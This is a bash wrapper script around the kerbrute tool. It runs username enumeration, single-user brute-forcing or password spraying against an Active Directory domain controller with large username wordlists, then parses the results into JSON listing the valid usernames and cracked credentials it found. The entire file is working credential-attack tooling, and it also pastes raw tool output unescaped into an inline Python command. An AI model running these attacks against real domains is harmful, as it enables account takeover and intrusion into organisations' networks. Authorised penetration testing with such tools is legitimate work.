#!/bin/bash
# kerbrute_wrap.sh
DOMAIN="$1"
DC_IP="$2"
ACTION="${3:-userenum}"   # userenum | bruteuser | passwordspray
WORDLIST="${4:-/opt/wordlists/SecLists/Usernames/xato-net-10-million-usernames-dup.txt}"
USER="${5:-}"
PASS="${6:-}"

if [ ! -f "$WORDLIST" ]; then
    WORDLIST=/opt/wordlists/SecLists/Usernames/top-usernames-shortlist.txt
fi

case "$ACTION" in
  userenum)
    OUTPUT=$(kerbrute userenum --dc "$DC_IP" -d "$DOMAIN" "$WORDLIST" 2>&1)
    ;;
  bruteuser)
    OUTPUT=$(kerbrute bruteuser --dc "$DC_IP" -d "$DOMAIN" "$WORDLIST" "$USER" 2>&1)
    ;;
  passwordspray)
    OUTPUT=$(kerbrute passwordspray --dc "$DC_IP" -d "$DOMAIN" "$WORDLIST" "$PASS" 2>&1)
    ;;
esac

python3 -c "
import json, re

output = '''$OUTPUT'''
valid_users = []
valid_creds = []

for line in output.split('\n'):
    # Valid user
    um = re.search(r'VALID USERNAME:\s+(\S+)', line)
    if um: valid_users.append(um.group(1))
    # Valid cred
    cm = re.search(r'VALID LOGIN:\s+(\S+)', line)
    if cm: valid_creds.append(cm.group(1))

print(json.dumps({
    'status': 'ok',
    'domain': '$DOMAIN',
    'dc_ip': '$DC_IP',
    'action': '$ACTION',
    'valid_users': valid_users,
    'valid_credentials': valid_creds,
    'total_valid_users': len(valid_users),
    'total_valid_creds': len(valid_creds),
    'raw': output[:2000]
}))
"
